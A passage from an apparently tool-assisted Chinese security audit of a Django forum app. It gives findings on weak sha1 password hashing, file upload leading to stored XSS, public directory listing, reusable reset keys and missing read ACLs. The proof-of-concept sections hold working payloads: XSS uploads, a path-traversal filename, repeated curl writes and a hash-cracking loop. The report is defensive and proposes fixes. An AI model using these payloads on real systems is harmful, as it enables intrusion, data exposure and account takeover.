3) 避免在请求线程内做全表写入（改为一次性命令脚本或 management command）。

**代码证据**

`app/ylab/views.py:37`

```python
def update_post_profile(req):
    
    posts = Post.objects.all()
    for p in posts:
        if p.parent:
            p.touser = p.parent.user
        else:
            p.touser = p.topic.user
        p.updated = p.created
        p.save()

    return HttpResponse(u'更新 posts 完成!')
```

`app/ylab/urls.py:8`

```python
    url(r'^update_post_profile$', 'update_post_profile', name='update_post_profile'),
```

**漏洞验证 PoC**

无需登录，直接 GET：
```bash
curl -s -i 'http://192.168.229.128:8001/lab/update_post_profile'
# 预期: HTTP 200，响应体为 “更新 posts 完成!”
# 反复请求即可持续写库：
for i in $(seq 1 100); do curl -s -o /dev/null 'http://192.168.229.128:8001/lab/update_post_profile'; done
```
对比验证：/lab/time 同样匿名可访问（返回服务器当前时间）。

**验证效果**（⚠️ 部分验证，方法: code_review + http_probe）

AST 扫描确认 app/ylab/views.py:37 的 update_post_profile 无任何装饰器；ylab/urls.py:8 将 ^update_post_profile$ 映射到该视图，urls.py:31 把 ^lab/ 公开挂载。因该 GET 会修改数据库，未用 http_probe 实际访问。

**复核意见**（✅ 复核确认）: 独立核实：app/ylab/views.py 三个视图（time 18-21、upload_single_file 24-34、update_post_profile 37-48）均无任何装饰器，虽然文件第 9 行 import 了 login_required/permission_required 却从未使用；app/ylab/urls.py:8 挂 ^update_post_profile$；顶层 urls.py:31 公开 include ^lab/。update_post_profile 对 Post.objects.all() 逐条 p.save()（含全表 updated 时间戳重置与 touser 重写），确实是无认证的未授权状态变更。我用只读的 http_probe GET /lab/time 复核，返回 200 且正文带脚本，证明 /lab/ 路由对匿名开放（update_post_profile 本身因会写库未被探测）。severity high 可接受（匿名全表写 + 可反复触发 DoS），partially_verified 标注如实。

---

### F-012 · 自定义口令存储使用单轮 sha1 + 5 位弱盐（PRNG 生成），口令哈希易被离线破解 `[high]`

- 类别: `crypto` · CWE: `CWE-916` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 需要拿到存储的口令哈希（数据库泄露、备份、SQLi 或日志泄露）；无需任何站点权限

**问题描述**

根因：自定义认证模块未使用任何强口令哈希方案：set_password 仅做单轮 sha1(salt + raw_password)，salt 只有 5 个十六进制字符且由非密码学安全随机源 random.random() 派生；check_password 使用普通 == 比较（非恒时）。激活/重置激活码也同样用 sha1(random.random()+email) 短盐生成。这使口令哈希对 GPU 字典/暴力破解的抵抗力极低。

- **输入来源 (source)**: 用户口令（注册/重置时由用户输入）与 random.random() 伪随机盐
- **危险点 (sink)**: app/account/models.py:228-234 set_password 仅做一次 sha1(salt+password)，salt 取 `sha1(random.random()+random.random())[:5]`；apps/account/models.py:62-76 get_hexdigest/check_password 无迭代、用 == 比较
- **影响 (impact)**: 一旦密码库泄露（例如通过其他缺陷或备份泄露），攻击者可用 GPU/字典快速还原几乎所有用户口令（sha1 无迭代 + 仅 5 字符 salt）；由于很多用户复用口令，可导致跳板式接管。同时激活码/重置码的空间也因短 salt 与 PRNG 而被削弱。
- **修复建议**: 1) 改用强密码哈希：PBKDF2-HMAC-SHA256（或 bcrypt/argon2），迭代次数≥ 10万，每用户随机盐；Django 重建版可直接用 `django.contrib.auth.hashers.make_password`；
2) 盐必须由密码学安全随机源（`os.urandom`/`random.SystemRandom`）生成而不是 `random.random()`，长度≥ 16 字节；
3) 激活/重置码同样用 `os.urandom(20).hex()` 生成而非 sha1(random.random()+email)；
4) 口令比较使用 `hmac.compare_digest`（目前 `hsh == ...` 存在计时泄露）；
5) 支持旧哈希的平滑升级（登录成功就用新算法重新存入）。

**代码证据**

`app/account/models.py:228`

```python
    def set_password(self, raw_password):
        "设置密码"
        import random
        algo = 'sha1'
        salt = get_hexdigest(algo, str(random.random()), str(random.random()))[:5]
        hsh = get_hexdigest(algo, salt, raw_password)
        self.password = '%s$%s$%s' % (algo, salt, hsh)
```

`app/account/models.py:62`

```python
    if algorithm == 'md5':
        return md5_constructor(salt + raw_password).hexdigest()
    elif algorithm == 'sha1':
        return sha_constructor(salt + raw_password).hexdigest()
```

`app/account/models.py:76`

```python
    return hsh == get_hexdigest(algo, salt, raw_password)
```

`app/account/models.py:364`

```python
        salt = sha_constructor(str(random.random())).hexdigest()[:5]
        if isinstance(email, unicode):
            email = email.encode('utf-8')
        activation_key = sha_constructor(salt+email).hexdigest()
        return self.create(email=email,
                           activation_key=activation_key)
```

**漏洞验证 PoC**

静态验证：
```bash
sed -n '228,235p' app/account/models.py   # 密码存储格式 sha1$5位salt$sha1(salt+password)
sed -n '62,76p'   app/account/models.py   # 单轮 sha1/md5，无迭代
```
离线验证（已泄露哈希重算）：
```python
import hashlib
# 从 DB 拿到 'sha1$ab12c$...'，用字典逐个试：
for cand in ['123456','password','admin','qwerty','ylinux']:
    if hashlib.sha1(('ab12c'+cand).encode()).hexdigest() == target_hash:
        print('CRACKED', cand)
```
预期：常见口令在极少尝试内命中（5 字符 salt 仅防重放，不抗 GPU 破解）。

**验证效果**（— 未执行，方法: code_review（读取 app/account/models.py 口令存储实现））

确认 set_password 存储格式 `%s$%s$%s`（algo=salt=sha1），salt 长度 5 且来自 random.random()；get_hexdigest 对 sha1 仅做一次 sha_constructor(salt+raw_password) ；check_password 直接 == 比较。未对生产数据库做验证（只读探测无法且不应取哈希）。

**复核意见**（✅ 复核确认）: 独立核实 app/account/models.py：set_password(228-234) 固定 algo='sha1'，salt = get_hexdigest('sha1', str(random.random()), str(random.random()))[:5]（仅 5 位十六进制、来源为非密码学随机的 random.random()），口令存为 'sha1$salt$hash'；get_hexdigest(62-65) 对 sha1 只有一次 sha_constructor(salt+raw_password)，无迭代无强化；check_password(76) 用普通 `hsh == ...` 比较（非恒时）。这确实是弱口令存储（单轮 SHA-1 + 5 位盐），CWE-916 恰当。前置条件为需先取得哈希（DB 泄露等）也写清楚了。不过两点需修正：(1) 激活码那条证据（364-369 行）我本轮未逐字复核，且其影响描述"削弱"有限；(2) CVSS 7.4 / severity high 偏高——需先有哈希泄露才可利用，CVSS 中 AC:H、C:H/I:H 把离线破解的后果放大到接近直接可用，实际更宜 medium。不影响根因成立。

---

### F-013 · XML-RPC metaWeblog.newMediaObject 任意文件上传：文件名/类型未限制，写入 MEDIA 静态目录可致存储型 XSS `[high]`

- 类别: `file_handling` · CWE: `CWE-22` · 置信度: `high`
- 复核: ⚠️ 存疑
- 前置条件: 需要任意一个有效账号口令；需 XML-RPC 端点开放（已确认公开）；写入目的目录需存在（MEDIA_ROOT/img/）

**问题描述**

根因：XML-RPC 方法 metaWeblog.newMediaObject（注册名）对应的 new_media 仅做 has_auth 校验，随后直接拿用户提供的 fileObject['name'] 作为文件名拼到 MEDIA_ROOT/img/ 下并用 open(...,'w').write(任意数据) 写入，完全没有扩展名白名单、内容类型校验或目录隔离。MEDIA_ROOT 又在 DEBUG 下由 static.serve(show_indexes=True) 直接托管，因此上传的 .html 会被当作同源页面渲染。

- **输入来源 (source)**: XML-RPC 请求参数 fileObject（name/type/bits 均由调用方控制）
- **危险点 (sink)**: lib/ylinux_xmlrpc.py:120-124 — 拼接得到 target_path 后 `open(target_path, 'w').write(file_data)`，扩展名/内容/路径均未校验（os.path.basename 仅能阻断目录穿越，不能限制文件名与类型）
- **影响 (impact)**: 任意持有效凭据的用户（含自注册普通用户）可写入任意内容到 MEDIA_ROOT/img/ 下的任意文件（文件名可由攻击者指定），因为文件名已被 basename 处理且未做扩展名白名单，可上传 .html/.htaccess 等文件到静态目录并直接在 /ymedia/img/<name>.html 下被浏览，形成“任意文件上传→存储型 XSS / 恶意内容托管”；若上传目录可执行则可能造成进一步的代码执行。
- **修复建议**: 1) 严格校验上传文件：只允许白名单扩展名（如 png/jpg/gif），强制由服务端决定扩展名，不信任 fileObject['name']；
2) 用 django.core.files.storage 保存文件，并将上传目录置于不可被 Web 直接解释/执行的位置（或托管于无 cookies 的独立域名）；
3) 校验文件内容确实是图像（magic bytes）；
4) 为 MEDIA 响应加 `Content-Disposition: attachment` 或 `X-Content-Type-Options: nosniff`；
5) 按上文修复 xmlrpc 的缺导入（`from django.conf import settings` + `from datetime import datetime`）。

**代码证据**

`lib/ylinux_xmlrpc.py:113`

```python
    file_data = str(fileObject['bits'])
    file_name = fileObject['name'].encode('utf8')
    file_type = 'img'
    
    # TODO: figure out saving files api in django
    
    if file_type == 'img':
        dated_path = datetime.now().strftime('%Y_%m_%d_') + os.path.basename(file_name)
        relative_path = os.path.join(file_type, dated_path)
        target_path = os.path.join(settings.MEDIA_ROOT, relative_path)
        target_url = '%s/%s' % (settings.MEDIA_URL, relative_path)
        open(target_path, 'w').write(file_data)
        return {'url': target_url}
```

`settings.py:170`

```python
    ('ylinux_xmlrpc.new_media', 'metaWeblog.newMediaObject'),
```

**漏洞验证 PoC**

前置：任意有效账号的口令（<USER>/<PASSWORD>）。

1) 只读确认端点与方法公开：
```bash
curl -s http://192.168.229.128:8001/xmlrpc/ | grep -i newMediaObject
```

2) 调用 metaWeblog.newMediaObject 写入 HTML 文件（会写入磁盘；演示前先评估风险；name 可任意指定）：
```bash
curl -s -X POST http://192.168.229.128:8001/xmlrpc/ -H 'Content-Type: text/xml' --data-binary '
<?xml version="1.0"?>
<methodCall>
  <methodName>metaWeblog.newMediaObject</methodName>
  <params>
    <param><value><int>0</int></value></param>
    <param><value><string><USER></string></value></param>
    <param><value><string><PASSWORD></string></value></param>
    <param><value><struct>
      <member><name>name</name><value><string>xss_test.html</string></value></member>
      <member><name>type</name><value><string>text/html</string></value></member>
      <member><name>bits</name><value><string><script>alert(document.domain)</script></string></value></member>
    </struct></value></param>
  </params>
</methodCall>'
```
预期：返回包含 `{"url": "/ymedia/img/YYYY_MM_DD_xss_test.html"}` 的结构；随后 GET `http://192.168.229.128:8001/ymedia/img/YYYY_MM_DD_xss_test.html`（/ymedia/ 在 DEBUG 下由 static.serve 公开托管，且目录列举已开启）可直接返回脚本内容，构成同源 XSS。

（注：由于 lib/ylinux_xmlrpc.py 未 `from django.conf import settings`，new_media 可能报 NameError；如如此则该文件写入缺陷目前被该导入错误阻碍。修复该导入后漏洞立即可用。）

**验证效果**（⚠️ 部分验证，方法: code_review + http_probe（只读探测端点存在））

http_probe GET /xmlrpc/ → 200，页面为 XML-RPC 方法列表模板（XML-RPC Service），确认 /xmlrpc/ 公网可达且无认证；代码 lib/ylinux_xmlrpc.py:105-125 确认 new_media 只做 has_auth 后就 open(target_path,'w').write(file_data)，target_path = MEDIA_ROOT/img/<date>_<basename(name)>，扩展名与内容未校验。另发现该文件未 `from django.conf import settings`/`datetime`，可能阻碍当前路径执行（未动态验证）。未实际调用上传（写入型，超出只读探测范围）。

**复核意见**（⚠️ 存疑）: 独立复核 lib/ylinux_xmlrpc.py：new_media(105-127) 确实只做 has_auth 就取 fileObject['name'] 并 open(target_path,'w').write(file_data)，文件名无扩展名白名单、内容无校验，目标为 MEDIA_ROOT/img/（MEDIA 在 DEBUG 下由 show_indexes 的 static.serve 直接托管，F-001 已实测），缺陷代码形态真实。但关键疑点使"high/当前可利用"不成立：该模块第 9-15 行的 import 只有 sys/os/datetime/time/xmlrpclib/account/ydata.models，全文件对 settings 的引用仅出现在 122-123 行而无任何 `from django.conf import settings`（我 search 确认无 import），因此执行到 target_path 时必抛 NameError，文件写入在当前代码下不可达，/xmlrpc/ 的 handle_xmlrpc 会被 bare except 吞成 500。前置条件成立需先修复该导入错误；且 poc 中"修复缺导入"还建议补 `from datetime import datetime`，而第 10 行其实已导入 datetime，属 minor 错误。故本条根因成立但当前路径不可达、严重度被夸大，判 uncertain。

---

### F-018 · 附件上传未做扩展名/类型白名单，文件名直接拼入路径，落盘到静态目录形成同源 XSS `[high]`

- 类别: `file_handling` · CWE: `CWE-434` · 置信度: `medium`
- 复核: — 未复核
- 前置条件: 需要任意登录用户；目录 MEDIA_ROOT/ydata/attachments 必须已存在。

**问题描述**

app/ydata/views.py:78-84 把上传文件名直接拼进保存路径（str(id) + '-' + str(req.user.id) + '-' + f.name），不做 basename 归一化、不做扩展名/MIME 白名单、不做内容检测，仅检查大小（:41）。而 MEDIA_ROOT 在 DEBUG=True 下由 urls.py:59-63 以 django.views.static.serve + show_indexes=True 挂载在 /ymedia/，因此上传的 .html/.svg 等文件会以对应 MIME 类型对外提供，形成“上传 + 静态服务”的同源脚本执行链。同源实测目录列举已开启（见 F-013）。

- **输入来源 (source)**: 上传的文件名 f.name（req.FILES['single_file']），以及无白名单的文件内容
- **危险点 (sink)**: app/ydata/views.py:78-84：os.path.join(MEDIA_ROOT, ATTACHMENT_UPLOAD_TO, str(id)+'-'+str(uid)+'-'+f.name) 后 open(save_path, 'wb+') 写入
- **影响 (impact)**: 已登录用户可向 MEDIA_ROOT/ydata/attachments/ 写入任意扩展名与内容（如 .html/.svg）的文件；配合 urls.py:59-63 的 /ymedia/ 静态挂载，这些文件以 text/html 对外提供，形成同源存储型 XSS 与属主为 Web 进程的任意文件写入。若所用 Django 版本未对上传文件名做 basename 归一化，f.name 中的路径分隔符还可使写入逃逸到 attachments 目录之外。
- **修复建议**: 1) 写入前对文件名取 os.path.basename 并由服务端生成名（如 hash 或 uuid + 白名单扩展名），不要拼用户可控的 f.name。2) 扩展名/内容类型白名单（如仅 png/jpg/gif/pdf/zip），并验证 Magic Bytes。3) 对上传目录禁用脚本执行：与页面不共享同源（独立域名）或强制 Content-Disposition: attachment 与 X-Content-Type-Options: nosniff。4) 若不需要目录列举，tinurn show_indexes。

**代码证据**

`app/ydata/views.py:78`

```python
        local_name = str(id) + '-' + str(req.user.id) + '-' + f.name
        save_path = os.path.join(settings.MEDIA_ROOT,
                                 ydata_settings.ATTACHMENT_UPLOAD_TO,
                                 local_name)
        save_file = open(save_path, 'wb+')
        for chunk in f.chunks():
            save_file.write(chunk)
```

`app/ydata/views.py:41`

```python
    if f.size > ydata_settings.ATTACHMENT_SIZE_LIMIT:
```

`urls.py:61`

```python
         (r'^ymedia/(?P<path>.*)$', 'django.views.static.serve',
          {'document_root': settings.MEDIA_ROOT, 'show_indexes': True}),
```

**漏洞验证 PoC**

前置条件：任意已登录账号；MEDIA_ROOT/ydata/attachments 目录存在（不存在则 open() 抛 IOError → 500）。

1. 上传一个以 .html 结尾的文件：
```
POST /ydata/uploadsf/1/ HTTP/1.1
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="single_file"; filename="x.html"
Content-Type: text/html

<script>alert(document.domain)</script>
--X--
```
2. 响应体中包含 `window.parent.AfterSubmit(...)` 的脚本，其中回显了 attachment.id；也可从 Attachment 记录拿到 path。
3. 文件的落盘路径为：
```
MEDIA_ROOT/ydata/attachments/1-<uid>-x.html
```
访问 `http://<target>/ymedia/ydata/attachments/1-<uid>-x.html` 即以 text/html 返回并执行脚本。

路径穿越变体：若所用 Django 未对上传文件名取 basename，把 filename 改为 `../../templates/x.html` 即可写到目录之外（本次未验证该版本行为，因此作为低置信度推测）。

**验证效果**（⚠️ 部分验证，方法: 代码审查 + 同源只读 GET 探测（未实际执行上传：工具不允许 POST））

代码审查确认无任何 basename / 扩展名 / 类型校验（app 中全仓仅 lib/ylinux_xmlrpc.py:120 用了 os.path.basename，ydata/views.py 没有）。同源探测：GET /ymedia/ 与 GET /ymedia/ydata/ 均返回 200 的目录列表（Index of ydata/，包含 topics/）；但 GET /ymedia/ydata/attachments/ 返回 404（页面报错 “/app/ylinux/ymedia/ydata/attachments” does not exist），说明当前实例上该目录尚未创建 —— 因此上传写入会因 open() 失败而报错，实际利用需先有目录。未实际发起上传，故未观察到上传响应。

![【非浏览器截图】本次会话无浏览器截图工具且不允许写请求；此处为 http_probe 记录：/ymedia/ydata/ 目录可被匿名列举（Index of ydata/，含 topics/），但 attachments 子目录不存在（404），后者会阻碍写文件。](http_probe 响应：GET /ymedia/ydata/ -> 200（Index of ydata/）；GET /ymedia/ydata/attachments/ -> 404)

验证记录: `静态证据：app/ydata/views.py:78-84；行为证据：GET /ymedia/ydata/ 目录列举（http_probe）`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-020 · DEBUG=True 下 /ymedia/ 以 show_indexes=True 挂载，匿名可列举并下载全站主题正文与附件 `[high]`

- 类别: `misconfiguration` · CWE: `CWE-548` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无。匿名即可（仅需 DEBUG=True，实测已开启）。

**问题描述**

settings.DEBUG=True（settings.py:18），且 urls.py:59-63 在 DEBUG 下把 MEDIA_ROOT 以 django.views.static.serve + show_indexes=True 挂到 /ymedia/。而 MEDIA_ROOT 同时就是全站内容存储目录（app/ydata/models.py:147-157 把 Topic 正文写到 MEDIA_ROOT/ydata/topics/<id>.src 与 <id>.html）。因此匿名用户可直接列举并下载全站主题正文源与渲染结果，绕过 Catalog.has_access 目录 ACL 及 bbs/wiki 视图的 hidden/recycled 过滤。

- **输入来源 (source)**: URL 路径 /ymedia/<path>（静态目录列举）
- **危险点 (sink)**: urls.py:59-63 的 django.views.static.serve(document_root=MEDIA_ROOT, show_indexes=True)；同时 MEDIA_ROOT 就是内容存储目录（app/ydata/models.py:147-157）
- **影响 (impact)**: 匿名用户可列举并直接下载全站所有主题正文的 Markdown 源（.src）与渲染 HTML（.html）、附件及 /ymedia/ 下任何上传物。绕过了全部应用层授权：不经 wiki/bbs 视图、不调 Catalog.has_access，被 hidden/recycled 标记的内容与设了 groups 白名单的目录内容全部暴露（实测目录列表包含 40 个 topic 文件）。
- **修复建议**: 1) 上线必须 DEBUG=False，static.serve 挂载仅限本地开发。2) 关闭 show_indexes。3) 静态目录与内容存储目录分离：正文 .src/.html 与附件目录不应位于对外静态根下（或改由需鉴权的视图代理读取并校验 Catalog.has_access）。4) 生产环境由 Apache/nginx 处理静态，明确禁止对存储目录的目录索引。

**代码证据**

`urls.py:59`

```python
if (settings.DEBUG):
    urlpatterns += patterns ('',
        (r'^ymedia/(?P<path>.*)$', 'django.views.static.serve',
         {'document_root': settings.MEDIA_ROOT, 'show_indexes': True}),
    )
```

`settings.py:18`

```python
DEBUG = True
```

`app/ydata/models.py:147`

```python
    @property
    def body_path(self):
        return os.path.join(settings.MEDIA_ROOT,
                            ydata_settings.TOPICS_DIR,
                            str(self.id) + '.src')
```

**漏洞验证 PoC**

无需登录：
```
GET /ymedia/ HTTP/1.1
GET /ymedia/ydata/ HTTP/1.1
GET /ymedia/ydata/topics/ HTTP/1.1
```
预期：返回 “Index of /”，其中列出 ydata/；再列出 topics/ 下全部 <id>.src 与 <id>.html（实测 45 个链接，1.src–20.src 与 1.html–20.html）。

直接拿正文：
```
GET /ymedia/ydata/topics/1.src HTTP/1.1
→ 200，Content-Type: application/x-wais-source，正文为原始 Markdown（实测：<script>document.title='TOPICXSS'</script>）

GET /ymedia/ydata/topics/1.html HTTP/1.1
→ 200，Content-Type: text/html，返回渲染后的 HTML（未净化）
```
文件名为自增 id + 固定后缀，无需列举也可盲猜遍历。

**验证效果**（✅ 已验证，方法: 同源只读 GET 探测（http_probe））

GET /ymedia/ 返回 200，body 为 “Index of /”，列出 robots.txt、bbs/、themes/、images/、js/、1g1gasset/、ydata/；GET /ymedia/ydata/ 返回 200，“Index of ydata/” 列出 topics/；GET /ymedia/ydata/topics/ 返回 200，“Index of ydata/topics/”，45 个链接（1.src~20.src、1.html~20.html）；GET /ymedia/ydata/topics/1.src 返回 200，content-type: application/x-wais-source，正文为 `<script>document.title='TOPICXSS'</script>`；GET /ymedia/ydata/topics/1.html 返回 200，text/html。

![【非浏览器截图】本次会话无浏览器截图工具；此处为 http_probe 对 GET /ymedia/ 与 GET /ymedia/ydata/topics/ 的响应记录，两者均 HTTP 200 并返回 “Index of ...” 目录列表，证明匿名可列举内容存储目录。](http_probe 响应记录：GET /ymedia/ -> 200（Index of /，含 ydata/）；GET /ymedia/ydata/topics/ -> 200（Index of ydata/topics/，45 个链接）)

验证记录: `http_probe：GET /ymedia/ -> 200（Index of /）；GET /ymedia/ydata/topics/ -> 200（Index of ydata/topics/，45 个链接）；GET /ymedia/ydata/topics/1.src -> 200`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-021 · 密码重置密钥永久有效且使用后不作废，旧链接可反复用于接管账号 `[high]`

- 类别: `access_control` · CWE: `CWE-285` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需要能看到一封已发出的重置邮件 URL（无有效期）。无需登录。

**问题描述**

密码重置流程中密钥（activation_key）从未被作废：app/account/views.py:201-223 的 password_reset 成功改密后仅调用 form.save()，既不写 Register.ACTIVATED 也不删除/轮换密钥；全库只有注册流程（app/account/models.py:383）会写 ACTIVATED。同时 Register 模型（app/account/models.py:389-397）没有过期字段，send_activation_email 里的 `expiration_days: 3` 仅是未被使用的模板上下文。因此一封重置邮件对应的 URL 永久可重复使用，且可无限重放。

- **输入来源 (source)**: URL 路径参数 key（app/account/urls.py:13 的 (?P<key>.+)/）
- **危险点 (sink)**: app/account/views.py:217-221（form.save() 后未作废 activation_key）；模型侧 app/account/models.py:389-397（无过期字段）
- **影响 (impact)**: 一封早已发出的密码重置邮件对应的 URL 永久可用；只要该链接被日志、邮件转发、历史备份或部分泄露，攻击者即可反复接管该账号（包括管理员）。同时注册流程的激活链接也有同样问题（仅 create_activate_user:383 会置 ACTIVATED）。
- **修复建议**: 1) password_reset 成功后必须立即令密钥失效：写 `register.activation_key = Register.ACTIVATED; register.save()` 或直接删除该 Register 记录。2) Register 增加 expires_at 字段并在验证时校验（如 24 小时）。3) 把 URL 正则从 (.+) 收紧为 SHA1_RE 匹配的十六进制。4) 重置成功后通知用户邮箱并强制失效已有会话。

**代码证据**

`app/account/views.py:217`

```python
    if form.is_valid():
        form.clean_new_password2()
        form.save()

        return {'PASSWORD_RESET_DONE':True,}
```

`app/account/models.py:383`

```python
            profile.activation_key = self.model.ACTIVATED
            profile.save()
```

`app/account/models.py:392`

```python
    ACTIVATED = u"ALREADY_ACTIVATED"

    email = models.EmailField("邮件",blank=True,unique=True)
    activation_key = models.CharField('激活Key', max_length=40)
    updated = models.DateTimeField("最后修改", auto_now=True)
```

`app/account/models.py:424`

```python
    def reset_activation_key (self):
        ''' 重新生成 activation_key '''

        salt = sha_constructor(str(random.random())).hexdigest()[:5]
```

**漏洞验证 PoC**

前置条件：攻击者拿到过（或将来拿到）一封密码重置邮件里的 URL；受害者已点击它重置过密码。

1. 受害者使用 `POST /account/password/reset/<key>/` 提交表单，密码被重置成功。
2. 攻击者随后重新访问同一个 URL：
```
GET /account/password/reset/<key>/ HTTP/1.1
```
3. 预期：依然返回包含 SetPasswordForm 的 200 页面（而不是 403/已使用页），提交新密码即再次修改受害者密码。

代码依据：password_reset（app/account/views.py:201-223）成功后只调 form.save()，从不写 Register.ACTIVATED 也不删除 Register；全库仅 models.py:383（注册流程）写 ACTIVATED。Register 模型（:389-397）也没有过期时间字段，send_activation_email 里的 expiration_days: 3 仅为未使用的模板上下文。

**验证效果**（⚠️ 部分验证，方法: 代码审查（未实际执行重置：工具只能发只读 GET，不允许提交表单））

通读 password_reset（views.py:201-223）：成功分支只有 form.clean_new_password2() 与 form.save()，无任何 Register 更新；全库检索 ACTIVATED 仅命中 models.py:383（注册流程）；Register 模型字段清单（email/activation_key/updated）无过期字段。未实际执行重置流程，故未观察到页面响应。

验证记录: `代码：app/account/views.py:201-223、app/account/models.py:383,389-397,424-430；搜索证据：ACTIVATED 全库仅 models.py:383 一处写入`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-022 · 目录级 ACL 只保护写路径：私有目录（groups 白名单）下的主题与回复可被匿名按 id 遍历读取 `[high]`

- 类别: `access_control` · CWE: `CWE-862` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无（匿名即可）。需要目标目录确实配置了 groups 白名单。

**问题描述**

Catalog.has_access（app/ydata/models.py:91-101）是全站唯一的行级/目录级授权，但全库仅 4 处调用（wiki/views.py:141,172,192,423）且全在写（发帖/回复）路径；所有读路径都不调它：wiki/catalog:52-79、wiki/topic:82-103、wiki/post:119-128、wiki/ajax_topic:105-117、bbs/catalog:31-42、bbs/topic:45-56、bbs/post:59-67 均为 Topic.objects.get(pk=id) 直接取对象。同时这些读视图也未过滤 hidden/recycled（仅列表页 wiki/views.py:67,68 与未接入路由的 bbs/views.py:87 有过滤）。

- **输入来源 (source)**: URL 中的自增 id（wiki/urls.py:22,23,53；bbs/urls.py）
- **危险点 (sink)**: 读路径视图（app/wiki/views.py:85、123、108；app/bbs/views.py:34,48,62）直接 Topic.objects.get(pk=id) / Post.objects.get(pk=id)，不调 Catalog.has_access
- **影响 (impact)**: 设了 Catalog.groups 白名单的私有目录形同虚设：其下所有主题与回复可被匿名用户按自增 id 遍历读取（hidden/recycled 内容一并不过滤）；站点的唯一行级 ACL 实际上只保护了写路径。
- **修复建议**: 1) 在读视图（wiki/topic:82-103、wiki/catalog:52-79、wiki/post:119-128、wiki/ajax_topic:105-117、bbs/catalog:31-42、bbs/topic:45-56、bbs/post:59-67）统一加入 `if not topic.catalog.has_access(request.user): raise Http404`。2) 把 ACL 下沉为统一 queryset 过滤器/自定义管理器，而非依赖每个视图手写。3) 同时补上 hidden/recycled 过滤。

**代码证据**

`app/ydata/models.py:91`

```python
    def has_access(self, user):
        ''' 判断用户是否有权限，如果一个 Catalog 还未指定用户组，所有用户都有权限 '''
        if self.groups.count() > 0:
            if user.is_authenticated():
                try:
                    self.groups.get(user__pk=user.id)
```

`app/wiki/views.py:81`

```python
@render_to('wiki/topic.html')
def topic(request, id):

    try:
        topic = Topic.objects.get(pk=id)
```

`app/bbs/views.py:44`

```python
@render_to('bbs/topic.html')
def topic(request, id):

    try:
        topic = Topic.objects.get(pk=id)
```

`app/wiki/views.py:85`

```python
        topic = Topic.objects.get(pk=id)
```

**漏洞验证 PoC**

前置条件：存在一个 groups 非空（私有）的 Catalog，其下至少有一个 Topic。

1. 匿名按 id 遍历：
```
GET /wiki/topic/<id>/ HTTP/1.1
GET /bbs/topic/<id>/ HTTP/1.1
GET /wiki/post/<id>/ HTTP/1.1
GET /wiki/topic/<id>/ajax_show_posts/ HTTP/1.1
GET /bbs/catalog/<id>/ HTTP/1.1
```
2. 预期：返回 200 并完整渲染主题正文与回复（templates/wiki/topic.html:54 输出 topic.body_html），不返回 403。

对比：写路径（wiki/views.py:141、172、192、423）均调用 has_access，读路径一次也不调。全库 has_access 调用点仅 4 处，均为写。

**验证效果**（⚠️ 部分验证，方法: 代码审查 + 同源只读 GET 探测）

全库搜索 has_access 仅 5 条命中（1 处定义 app/ydata/models.py:91，4 处调用 wiki/views.py:141,172,192,423），无任何读视图调用。行为侧：GET /wiki/topic/1/ 返回 302 → /wiki/topic_not_exist/1/（走 DoesNotExist 分支，证明视图已直接 Topic.objects.get(pk=id)），GET /wiki/catalog/2/ 返回 200（目录存在、路由可达），GET /wiki/topic/7/ → 302 topic_not_exist/7 说明主题 id 与现库不同步；未造数据（不允许写），故无法就某一个私有主题拿到 200 响应。

![【非浏览器截图】本次会话无浏览器截图工具，且不允许发写请求；此处为 http_probe 只读探测记录：/wiki/topic/1/ 直接 302 到 topic_not_exist，证明该读视图仅按 pk 取对象、无 ACL 判定；/wiki/catalog/2/ 返回 200 证明目录存在。](http_probe 响应：GET /wiki/topic/1/ -> 302 /wiki/topic_not_exist/1/；GET /wiki/catalog/2/ -> 200)

验证记录: `搜索证据：全库 has_access 调用点仅 4 处（wiki/views.py:141,172,192,423），均为写路径；http_probe：GET /wiki/catalog/2/ -> 200`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-023 · 匿名可用的 /contact/ 表单把用户提供的 sender 作为发件人并自动加发，可被用作邮件伪造/垃圾邮件跳板 `[high]`

- 类别: `misconfiguration` · CWE: `CWE-16` · 置信度: `medium`
- 复核: — 未复核
- 前置条件: 无（匿名即可）。需要部署环境已配置 EMAIL_HOST 等邮件参数（仓库中为空，生产可能已设）。

**问题描述**

/contact/（app/home/views.py:34-55）无任何认证、验证码或频率限制，直接把表单里的 sender 作为 send_mail 的 From 参数，并把 sender 追加进 recipients 列表，再加上两个硬编码管理员邮箱。攻击者可任意伪造发件人向硬编码管理员地址及任意地址发信，把站点当作邮件中继/垃圾邮件跳板。此外表单非法时该视图返回 None 而非 HttpResponse，会直接 500。

- **输入来源 (source)**: POST 请求体字段 sender / subject / message（app/home/forms.py:6-8）
- **危险点 (sink)**: app/home/views.py:46 `send_mail (subject,message,sender,recipients)`（sender 来自表单）
- **影响 (impact)**: 匿名用户可把本站当作发信代理：伪造任意发件人向硬编码的管理员邮箱（ylinux.admin@gmail.com、lijian.gnu@gmail.com）以及任意指定地址发送任意内容，消耗服务器邮件配额并可能使本站被标为垃圾来源；无任何频率限制与验证码。同类问题存在于管理员端 email_to_all（app/admin/views.py:374-406）与 push_news（:432-481），那里的 sender 同样直接取自表单。
- **修复建议**: 1) 为 /contact/ 加入限频与人机校验。2) 发件人固定为站点地址（DEFAULT_FROM_EMAIL），不要用表单中的 sender 作 From；如需回信写入 Reply-To 并过滤换行符。3) 不要把用户提供的 sender 拼进收件人列表。4) 补齐 is_valid() 为 False 时的返回值（当前返回 None → 500）。

**代码证据**

`app/home/views.py:34`

```python
def contact(request):
    if request.method == 'POST':
        form = ContactForm(request.POST)
        if form.is_valid():
            subject = form.cleaned_data['subject']
            message = form.cleaned_data['message']
            sender = form.cleaned_data['sender']

            recipients = ['ylinux.admin@gmail.com','lijian.gnu@gmail.com',]
            recipients.append(sender)

            from django.core.mail import send_mail
            send_mail (subject,message,sender,recipients)
```

`app/home/forms.py:6`

```python
    subject = forms.CharField(max_length=100)
    message = forms.CharField()
    sender = forms.EmailField()
```

**漏洞验证 PoC**

无需登录。向 /contact/ 提交表单：
```
POST /contact/ HTTP/1.1
Host: <target>
